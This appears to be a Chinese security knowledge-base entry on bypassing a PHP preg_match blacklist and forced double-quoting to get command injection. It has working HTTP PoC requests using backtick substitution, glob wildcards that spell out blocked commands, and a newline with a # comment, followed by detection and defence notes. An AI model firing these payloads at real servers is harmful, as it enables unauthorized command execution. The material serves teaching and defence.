---
id: web-php-rce-command-regex-escape-backtick-glob-newline-bypass
title: PHP 命令注入绕过黑名单与强制双引号：preg_match 中 \\| 转义错误放行反引号，通配符 ? 绕命令名，换行 +
type: scenario
domain: web
path: web/php/rce
technique: php-command-injection-regex-escape-backtick-glob-newline-bypass
tags:
- php
- command-injection
- waf-bypass
- blacklist
- backtick
- glob
- regex
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:06:56+08:00'
  notes: 已对照原文源码与测试图核对正则 \| 转义缺陷、反引号逃逸、通配符与换行注释绕过；PoC 与原文一致
url: /docs/web/php/rce/web-php-rce-command-regex-escape-backtick-glob-newline-bypass/
draft: false
kb_aliases:
- 反引号命令替换绕过
- preg_match 转义错误绕过
- 通配符绕过命令黑名单
- 换行加注释闭合引号
- 强制双引号命令注入绕过
---

## 一句话结论

命令执行点用 `preg_match` 黑名单过滤 `a`、`b` 后把参数强制包进双引号再拼成 `file $a $b` 执行：正则里 `\\|` 的转义写法实际匹配的是“反斜杠+竖线/反引号”组合而非单独的反引号，导致反引号命令替换在双引号内仍可执行；再配合 `?` 通配符拼出被禁命令/路径、`%0a` 换行开启新命令、`#` 注释掉强制追加的结尾双引号，即可完成任意命令执行。

## 原理

- **强制双引号不是防护**：`$a = '"' . $a . '"'` 把参数包进双引号，普通命令字面量无法执行；但 shell 在双引号内仍会解释反引号命令替换（以及 `$(...)`），所以只要能注入反引号，命令照样执行。
- **黑名单的正则缺陷**：作者想同时禁用 `|` 与反引号，写成 `...|\\|\`|...`。在 PHP 双引号字符串中 `\\` 变成 `\`，最终正则片段是 `\|\``：`\|` 匹配字面竖线、`\`` 匹配字面反引号，二者是拼接序列而不是交替分支，因此单独的反引号不在黑名单内。文章用 `preg_match('/\\\\\|/is', '`uname`')` 验证返回 0，反引号未被拦截。
- **命令/路径黑名单用通配符绕过**：`ls`、`cat`、`find`、`grep` 等命令名和 `/bin`、`/usr/bin` 等路径在黑名单中，但 shell 通配符 `?` 可匹配任意单字符，`/usr/b??/???d` 即 `/usr/bin/find`，`/?in/gre?` 即 `/bin/grep`；同时避免出现被禁子串。
- **换行与注释闭合引号**：第二个参数 `b` 中注入 `%0a` 换行，使最终命令变成两行；第二行末尾用 `%20#`（空格 + `#`）把强制追加的结尾双引号注释掉，第二行即成为独立可执行命令。
- **成立边界**：黑名单未禁用反引号、`?`、`%0a`、`#`；`system` 可用；Web 层对参数做 URL 解码但不额外过滤。

## 触发条件

- PHP 代码把 `$_GET['a']`、`$_GET['b']` 等参数拼接进 `system`/`exec` 等命令执行函数。
- 过滤方式为 `preg_match` 关键词黑名单 + 强制双引号包裹，且正则转义写法有误。
- 目标 shell 为 Linux（通配符、`#` 注释、反引号语义成立）。

## 利用步骤

1. 传 ``?a=`uname` `` 观察是否执行；若返回内核信息，说明反引号未被黑名单拦截且双引号内命令替换生效。
2. 列目录：`?a=`dir /``（`ls` 被禁时用 `dir`），或用通配符拼出命令。
3. 查找文件：`?a=`/usr/b??/???d / -name ?lag`` 等价于 `/usr/bin/find / -name flag`。
4. 搜内容：`?a=`/?in/gre?%20-R%20ctf`` 等价于 `/bin/grep -R ctf`，`%20` 为空格。
5. 若出题方修补了反引号，可用换行 + 注释预期解：`?a=\&b=%0a/???/gr?p%20-R%20ctf%20%23`，最终执行两行命令，第二行 `/???/gr?p -R ctf #"` 中的 `#` 吞掉结尾引号。

## PoC

```http
GET /?a=`uname` HTTP/1.1
Host: target
```

```http
GET /?a=`dir /` HTTP/1.1
Host: target
```

```http
GET /?a=\&b=%0a/???/gr?p%20-R%20ctf%20%23 HTTP/1.1
Host: target
```

最终命令形如：

```text
file "\" "
/???/gr?p -R ctf #"
```

## 变体与关联

- `$(...)` 命令替换在双引号内同样生效，若反引号被真正过滤可尝试 `$()`。
- 通配符还可用于绕过文件名/扩展名黑名单（`?lag`、`fla?`）。
- 黑名单正则的转义问题也常见于 `\\`、`\*`、`\(` 等写法：在 PHP 字符串里多一层转义就会改变匹配语义，审计时应在最终正则层面验证。

## 检测与防御

- 检测：审计 `preg_match` 黑名单与命令拼接代码，核对正则实际语义；日志关注参数中的反引号、`$(`、`?` 通配、`%0a`、`#`。
- 防御：不要拼接 shell 命令，使用参数化 API（如 `escapeshellarg` + 固定命令、避免 `system`）；黑名单改为白名单并禁用 shell 元字符；在最终执行前统一过滤，而不是在参数级各自过滤。
